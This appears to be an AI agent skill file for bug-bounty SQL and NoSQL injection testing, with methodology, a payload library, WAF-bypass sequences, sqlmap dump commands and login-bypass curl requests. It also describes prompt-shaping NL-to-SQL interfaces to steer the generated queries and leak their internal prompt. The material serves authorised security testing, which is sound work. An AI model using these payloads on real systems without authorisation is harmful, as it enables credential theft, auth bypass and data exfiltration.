---
name: bb-sqli
description: "SQL injection: error, blind, time-based and OOB proof, UNION extraction, WAF bypass."
---

# SQL Injection — Bug Bounty Skill

## Overview

SQL injection is what happens when user input reaches a database query as *code* rather than as
*data*. The application concatenates a value into a statement, the database parses the result, and
the attacker's characters change the query's structure. It is old, it is well understood, and it is
still found constantly — largely because the places it survives are the places developers believe are
not user input.

Three facts shape a modern SQLi hunt:

1. **The dangerous sinks are not the obvious ones.** Prepared statements killed the classic
   `WHERE email = '$input'` case in most stacks. What survived is everything a parameterised API
   cannot express: `ORDER BY`/`SORT` column names, `LIMIT`/`OFFSET` values, table and column
   identifiers, `IN (...)` lists built by string join, and `LIKE` patterns assembled in code. Dynamic
   sorting is the canonical example — it is concatenated *because* the framework cannot parameterise
   a column name.
2. **A "filter" is not a fix.** An unrecognised or malformed filter can make the backend silently drop
   a `WHERE` clause and return the whole table. That looks like injection, behaves like injection, and
   is reported as injection — but confirming the actual mechanism matters, because it changes the fix
   and it changes what you can claim.
3. **The injection point may be a natural-language interface.** Where an LLM translates user questions
   into SQL and executes them against live data, the model is the query builder and prompt-shaped
   input is the payload. This is SQLi without SQLi: the class's impact (unauthorised data access) with
   a completely different root cause and detection method.

Where it hides:

- Search boxes, filters, sorting controls, report builders, export endpoints.
- Login forms (auth bypass), registration forms (duplicate-account logic), password reset.
- API parameters and JSON body fields — including nested and array-valued ones.
- Ordering/sorting parameters, pagination parameters, and anything naming a column.
- Headers that reach the database: `X-Forwarded-For`, `User-Agent`, `Referer` (logged to a table and
  later queried).
- Anywhere an identifier is used for a lookup: `?id=`, `?ref=`, `?cat=`.
- Search/report features on read-only replicas — teams downgrade these as "read-only, low impact",
  which is exactly why they are worth pursuing.

**The read-only replica is the most underrated SQLi target.** A replica segregated from the primary
ledger is still a database server, usually sharing infrastructure, with catalog tables and often
network reach to other databases. A blind injection there can enumerate the whole server's schema.

## Techniques & Methodology

### 1. Establish a baseline before injecting

Record the response for normal input: status, length, timing, and any reflected content. Every
inference technique is a *differential* — you cannot measure a delay or a length shift without
knowing the baseline. Send the same request several times to establish timing variance; on a slow
target a 1-second delay is noise, and you will need a longer sleep.

### 2. Detect with the cheapest probes first

The single most valuable probe is a lone quote. In a query like

```sql
SELECT * FROM users WHERE email = 'kalex@target-app.com';
```

a `'` in the value breaks the string literal and, if the app has not swallowed errors, produces a
syntax error. A quote is signal for two things at once: SQL injection *and*, on some applications,
business-logic behaviour where an unparseable filter is dropped.

Escalating probes, in order:

- `'` and `"` — syntax break.
- `' --` / `' #` / `'/*` — comment out the rest of the clause.
- `' OR '1'='1` and `' OR 1=1--` — boolean true.
- `' AND '1'='2` — boolean false; compare against the true case for a differential.
- `' AND SLEEP(5)--` (MySQL), `'; WAITFOR DELAY '0:0:5'--` (MSSQL),
  `' AND pg_sleep(5)--` (PostgreSQL) — time-based.
- `ORDER BY <n>` increasing until it errors — column count, which sets up `UNION`.

### 3. Work the blind case properly

When nothing is reflected and errors are hidden, you have two inference channels:

- **Boolean-based**: a condition that is true changes the response (length, status, a word, a row
  count). Bisect character by character.
- **Time-based**: a condition that is true introduces a measurable delay. Choose the sleep length
  from the *baseline variance*, not from habit — five seconds is a common default but a jittery
  target needs more.

A time-based payload that worked across a real engagement:

```
'XOR(if(now()=sysdate(),sleep(4),0))XOR'Z
```

A consistent four-second delay confirms the backend executed the injected command. `if(...)` with a
clock comparison is useful because it is a valid boolean expression in MySQL and survives many
sloppy filters that block the word `SLEEP` on its own.

### 4. Enumerate when UNION is blocked

When `UNION SELECT` throws a generic `500`, fall back to the system catalogs through the *blind*
channel rather than giving up on the read. On PostgreSQL that is `pg_catalog`; on MySQL
`information_schema`. Query the catalog tables the same way you would query application tables —
one condition at a time — and you recover schema without ever needing a working `UNION`.

```sql
-- confirm the connection's identity and privileges through a blind channel
SELECT current_user, version();
```

### 5. Exploit the ORDER BY / dynamic-sort sink

`ORDER BY` and `SORT BY` clauses in SQL are frequently concatenated because parameterised frameworks
do not natively support dynamic column sorting. Because the parameter lands as an identifier rather
than a value, quoting does not work the same way — but conditional expressions do:

```
?sort=id,(SELECT 1 FROM (SELECT SLEEP(5))x)
?sort=IF(1=1,name,price)
?sort=(CASE WHEN (1=1) THEN name ELSE price END)
```

Also test stacked statements and subqueries in the sort parameter; many apps validate the *value*
parameters and never look at the sort control.

### 6. Bypass the WAF, focus on the character it actually blocks

A real bypass sequence, preserved in order, from an engagement where `SLEEP` was blocked:

```
1234' AND sleep(5)                                              -> blocked
1234'//and//sleep(5)                                            -> failed
1234' // AND // slEEp(5)                                        -> blocked
1234' %2F%2A%2A%2FAnd%2F%2A%2A%2Fsleep(5)                       -> blocked
1234'%2F%2A%2A%2FAnd%2F%2A%2A%2F%0Asleep(5)                     -> blocked
1234'%2F%2A%2A%2FAnd%2F%2A%2A%2F%0Asleep(5%29                     -> PASSED
```

The lesson in the last two lines is the whole technique: the blocking rule was not about the space,
the comment syntax, or the word `AND`. It was triggered by the **closing parenthesis of `sleep()`**.
Once the `)` was percent-encoded as `%29`, the payload passed. Two consequences:

- **Encode one token at a time and re-test.** Bulk-obfuscating the whole payload hides which token
  the WAF is actually matching.
- **The blocked token is often not the interesting one.** Test the punctuation around your function
  calls as carefully as the function name.

Other evasion levers: mixed case (`sLeEp`), comment-as-whitespace (`/**/`), newline as whitespace
(`%0A`), `%09`/`%0B`/`%0C`, double encoding for proxies that decode once, and alternative function
equivalents (`BENCHMARK` instead of `SLEEP`, `||` concatenation quirks, `CONCAT`/`CHAR()` to break up
keywords).

### 7. Use sqlmap properly when it is the right tool

sqlmap is a confirmatory tool, not a discovery tool. Its two most valuable flags in real engagements:

- `-r inject.txt` — replay a saved raw request, which lets you test POST bodies, cookies and custom
  headers that are painful to express on the command line.
- `--ignore-redirect` — **critical** when the endpoint redirects. Without it sqlmap follows the
  `Location` header and the injection is never exercised. This one flag is the difference between
  "sqlmap found nothing" and a full dump.

Set `--level 3 --risk 3` when the point is obscure, and `--random-agent` to avoid being fingerprinted.
Confirm manually before running sqlmap on a low-risk-tolerance program.

### 8. Attack the login and the query builder, not just the data

- **Auth bypass**: `' OR 1=1--` in the username, or in the password field when the password is
  compared in SQL.
- **Duplicate-account logic**: injecting into the email field of a registration form to make the
  existence check return a row for a value that is not really taken.
- **Second-order**: input stored safely, then concatenated later — a saved profile name that later
  lands in a report query, or a header that is logged and then searched.
- **The AI/NL-to-SQL surface**: when a model translates questions into queries, feed it instructions
  that shape the generated SQL. The returned query stream frequently exposes the backend's internal
  prompt — schema, column constraints and filtering rules — even without a full injection. Treat a
  leaked internal prompt and schema as information disclosure, and treat controllable query
  generation as injection.

### 9. Follow stored values to their second query (second-order)

Second-order injection defeats first-order testing because **the endpoint that accepts the payload is
not the endpoint that is vulnerable**. The value is stored correctly and safely, then read back later
and concatenated on a different code path. The storing request being safe tells you nothing about the
using request.

Trace every value from where it is written to every place it is later read: profile fields, display
names, comments, addresses, cached lookups, log lines that a job re-parses, and queue payloads. At
each later read, ask whether the value is concatenated into a query or bound as a parameter.

The productive rule: **safe-for-storage is not safe-for-query.** A value escaped for storage or display
is still raw text to a query; only binding at the query sink protects it. Background jobs and scheduled
reports are the most common second-order sinks precisely because they build queries away from
request-time review.

Also note that **identifiers are never parameterised** — a stored value used as a column, table or
order term needs an allowlist, and binding does not apply to it. That is the usual way a stored value
becomes SQL structure.

### 10. Treat a silent sink as blind, not safe

A sink that returns no error and no data is the most common reason a real injection is dismissed: a
single probe looks inert. Mark the silent sinks explicitly — background jobs, count-only checks,
existence probes, endpoints returning a fixed status regardless of the row — and test them through an
inferential channel rather than concluding they are clean.

Choose the channel by what the sink gives you:

- **Boolean** — an input that makes a true condition and a false condition produce distinguishable
  responses (a length change, a different word, a status flip).
- **Timing** — a conditional delay, sized from the measured baseline variance.

Neither extracts out-of-scope data, which is what makes them the appropriate confirmation for a
sensitive sink.

### 11. NoSQL operator injection — a separate attack shape

A document store has no string to concatenate, so NoSQL injection does not look like SQL injection at
all. The bug is **structural**: when a filter is built directly from a request object, a field the code
expected to be a *scalar* can arrive as an *object*, and its keys become query operators.

The vulnerable pattern is `find({ user: req.body.user })` where `req.body.user` can be an object.
Escaping does nothing here — the attack changes the query's *shape* via types and keys, not via
dangerous characters. The fix is a type check, not a sanitizer.

Operator shapes, against a login or lookup:

```bash
# authentication bypass with $ne
curl -X POST http://target.tld/api/login -H "Content-Type: application/json" \
  -d '{"username": {"$ne": "invalid"}, "password": {"$ne": "invalid"}}'

# $gt
curl -X POST http://target.tld/api/login -H "Content-Type: application/json" \
  -d '{"username": {"$gt": ""}, "password": {"$gt": ""}}'

# $exists
curl -X POST http://target.tld/api/login -H "Content-Type: application/json" \
  -d '{"username": {"$exists": true}, "password": {"$exists": true}}'

# $regex matching anything
curl -X POST http://target.tld/api/login -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$regex": ".*"}}'
```

**Blind extraction by `$regex`.** Character by character, using the boolean response:

```bash
# is the first character 'a'?
-d '{"username": "admin", "password": {"$regex": "^a"}}'
# are the first two 'ab'?
-d '{"username": "admin", "password": {"$regex": "^ab"}}'
# enumerate usernames
-d '{"username": {"$regex": "^adm"}, "password": {"$ne": "invalid"}}'
```

**`$where` is code execution inside the database.** Some engines evaluate server-side JavaScript, and
untrusted input reaching `$where`, a mapReduce function or an aggregation expression runs with the
database's privileges. This is far rarer than operator injection and far more severe:

```bash
-d '{"$where": "this.username == \"admin\""}'
-d '{"$where": "sleep(5000) || this.username == \"admin\""}'
-d '{"$where": "this.password.match(/^a/) != null"}'
```

**The URL is a body-parser away from the same bug.** Frameworks that parse bracketed query keys into
nested objects hand you operator injection through the URL, not just the POST body:

```bash
curl "http://target.tld/api/users?username[\$ne]=&password[\$ne]="
curl "http://target.tld/api/users?username[\$regex]=admin&password[\$gt]="
curl "http://target.tld/api/users?username[\$exists]=true"
curl "http://target.tld/api/users?username[\$in][]=admin&username[\$in][]=root"
```

And through headers, when one is merged into a query:

```bash
curl http://target.tld/api/profile -H "X-User-Id: {'\$ne': null}"
```

Tooling: `NoSQLMap` automates detection and exploitation against a saved request, and `nosqli` is a
lighter scanner. Both need the request shape, so capture it first.

```
python nosqlmap.py -u http://target.tld/api/login --method POST \
  --data '{"username":"test","password":"test"}'
nosqli scan -t http://target.tld/api/login -d '{"username":"*","password":"*"}'
```

Defences that actually stop it: cast each request field to its expected scalar type before it enters a
filter; reject objects where scalars are expected; validate the body against a schema; and disable
server-side JavaScript evaluation. A character sanitizer does not.

## Payload / Script Library

Detection and boolean probes:

```sql
'
' --
' #
'/*
' OR '1'='1
' OR 1=1--
' AND '1'='2
admin' --
' OR 'x'='x
```

Time-based, per engine:

```sql
-- MySQL
' AND SLEEP(5)--
'XOR(if(now()=sysdate(),sleep(4),0))XOR'Z
' AND (SELECT 1 FROM (SELECT SLEEP(5))x)--

-- PostgreSQL
'; SELECT pg_sleep(5)--
' AND pg_sleep(5)--

-- MSSQL
'; WAITFOR DELAY '0:0:5'--
' IF 1=1 WAITFOR DELAY '0:0:5'--
```

Column-count discovery for UNION:

```sql
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--      -- increase until the response changes or errors
```

UNION extraction (once the column count is known):

```sql
GET /products?search=shoes' UNION SELECT username, password FROM users--
' UNION SELECT NULL,table_name FROM information_schema.tables--
' UNION SELECT NULL,column_name FROM information_schema.columns WHERE table_name='users'--
```

WAF-evasion working payload (the `)` encoded as `%29` is the operative change):

```
1234'%2F%2A%2A%2FAnd%2F%2A%2A%2F%0Asleep(5%29
```

**XML hex entities bypass keyword WAFs.** Where the injection point is inside an XML or SOAP body,
encode the letters of your keywords as XML entities — the parser decodes them, the WAF never sees the
keyword:

```
&#x53;          # 'S'
&#x55;NION &#x53;ELECT
```

This survives a filter that blocks `UNION SELECT` as a literal string. Hackvertor (Burp extension)
automates the encoding. Test it wherever the body is XML rather than form-encoded or JSON.

Fingerprint the engine before choosing extraction syntax — the differences are reliable:

| Signal | MySQL | MSSQL | PostgreSQL | Oracle |
|---|---|---|---|---|
| Error text | `MySQL` | `SQL Server` | `PG` | `ORA-` |
| Version | `VERSION()`, `@@version` | `@@version`, `DB_NAME()` | `version()` | `banner FROM v$version` |
| Concat | `CONCAT('a','b')` or `'a' 'b'` | `'a'+'b'` | `'a'\|\|'b'` | `'a'\|\|'b'` |
| Comment | `#` or `-- ` | `-- ` | `-- ` | `-- ` |

Dynamic-sort injection:

```
?sort=id,(SELECT 1 FROM (SELECT SLEEP(5))x)
?sort=IF(1=1,name,price)
?sort=(CASE WHEN (1=1) THEN name ELSE price END)
```

Catalog enumeration through a blind channel (PostgreSQL):

```sql
' AND (SELECT substr(string_agg(tablename,','),1,1) FROM pg_tables WHERE schemaname='public')='a'--
```

sqlmap against a saved request, and against a sort parameter:

```bash
# replay a saved raw request; --ignore-redirect is essential when the endpoint redirects
sqlmap -r inject.txt -p nama --level 3 --risk 3 --random-agent --batch --ignore-redirect --dbs

# then walk the schema
sqlmap -u "http://<TARGET_IP>/dashboard.php?search=test" \
  --cookie="PHPSESSID=<session_cookie>" --batch -D recruit_db --tables
sqlmap -u "http://<TARGET_IP>/dashboard.php?search=test" \
  --cookie="PHPSESSID=<session_cookie>" --batch -D recruit_db -T users -C username,password --dump
```

Filtering a URL corpus for database-adjacent files before hunting:

```bash
cat urls.txt | grep -iE '(backup|dump|export|database|db_backup|confidential|internal|private|secret|admin|root|users|employee|payroll|hr|finance|credential|password|token|api_key)' \
  >> sensitive_files.txt
sort -u sensitive_files.txt -o sensitive_files.txt
```

## Tools

- **sqlmap** — the reference exploitation tool. Use `-r` for raw requests and always consider
  `--ignore-redirect` on redirecting endpoints.
- **Burp Suite (Repeater + Intruder)** — manual differential testing. Intruder against a time-based
  payload with "response received" timestamps is often faster than a scanner for a single parameter.
- **Burp Scanner / active scan** — decent at the classic cases, blind to `ORDER BY` and to logic
  drops; treat its "no findings" as meaning "no classic pattern found".
- **`gf sqli`** — extract SQLi-shaped parameters out of a discovered URL set.
- **NoSQLMap** — for the NoSQL operator-injection variants (`$ne`, `$gt`, `$where`) on Mongo-backed
  APIs, which the SQL tooling will not find.
- **A timing harness** — a small script that sends the same request N times and reports mean and
  variance, so you can tell a real delay from jitter before you claim a time-based finding.
- **A local database of the target's engine** — being able to test payload syntax against a real
  MySQL/PostgreSQL build before sending it is faster than guessing.

## Testing Checklist

- [ ] Map every parameter that reaches a query, including JSON bodies, headers and cookies.
- [ ] Establish a baseline (status, length, timing, variance) for each candidate.
- [ ] Send a lone quote and compare — syntax error, length change, or silent filter drop.
- [ ] Test boolean true/false pairs for a differential in length or content.
- [ ] Test time-based payloads for the target's engine, with sleeps chosen from measured variance.
- [ ] Walk `ORDER BY <n>` to find the column count.
- [ ] Attempt `UNION SELECT` extraction once the column count is known.
- [ ] Where `UNION` is blocked, convert to a blind channel and read the system catalog.
- [ ] Test `ORDER BY`/`SORT`/`LIMIT`/`OFFSET` parameters, which parameterised APIs cannot protect.
- [ ] Test login, registration and password-reset fields for auth bypass and duplicate-account logic.
- [ ] Test headers that reach the database, and any second-order write-then-query path.
- [ ] Encode one token at a time against any WAF, watching specifically for punctuation (closing
      parentheses, commas) as the blocked character.
- [ ] For NL-to-SQL / AI query surfaces, probe whether generated SQL is controllable and whether the
      internal prompt or schema leaks in the response stream.
- [ ] On a read-only replica, enumerate the whole server's catalog rather than stopping at the app's
      own tables.
- [ ] Confirm exploitability manually before running an intrusive tool on production.

## Notes & Edge Cases

- **"Not injection" can look exactly like injection.** An unrecognised filter that makes the backend
  drop its `WHERE` clause returns the whole table — reported as SQLi, corrected to a logic flaw.
  Different cause, same wide-open result. Establish the mechanism before writing the report; the
  wrong root cause gets the fix wrong and invites a dispute.
- **A generic `500` is not a dead end.** It is the signal to switch from `UNION` to blind extraction.
  Do not treat an unhelpful error as a negative result.
- **Timing on a shared host is unreliable.** A real read-only replica on shared database
  infrastructure will produce noisy timings. Measure variance and pick a sleep well above it, or
  switch to a boolean channel.
- **The comment syntax that works depends on the engine and on what follows your payload.** `--`
  requires a trailing space in MySQL; `#` is MySQL-only; `/*...*/` is portable. When the payload is
  followed by more SQL, an unterminated comment is itself a syntax error.
- **Encoding interactions are the most common false negative.** A parameter that is URL-decoded
  twice, or that passes through a framework which re-encodes, needs the payload double-encoded in the
  right layer. If a payload works in Burp but not in the browser, suspect the encoding layer, not the
  vulnerability.
- **Duplicate reports are common on generic SQLi.** If the injection is behind an endpoint that is
  already known to be broken, expect duplicate. Look for an independent path to the same table.
- **Read-only does not mean low-impact.** The restriction is on the *application's* role, not on what
  an injected query can do. A shared replica gives you catalog access to every database on the host
  and often lateral network reach.
- **Do not run `--dump` on production without explicit authorisation**, and prefer a targeted
  `-C username,password` over a full table dump even then. The finding is the access, not the data.
- **AI-mediated querying changes the report.** If a model builds the query, the fix is not
  parameterisation alone — it is constraining what the model may generate and validating the emitted
  SQL. Say so, or the fix will not hold.
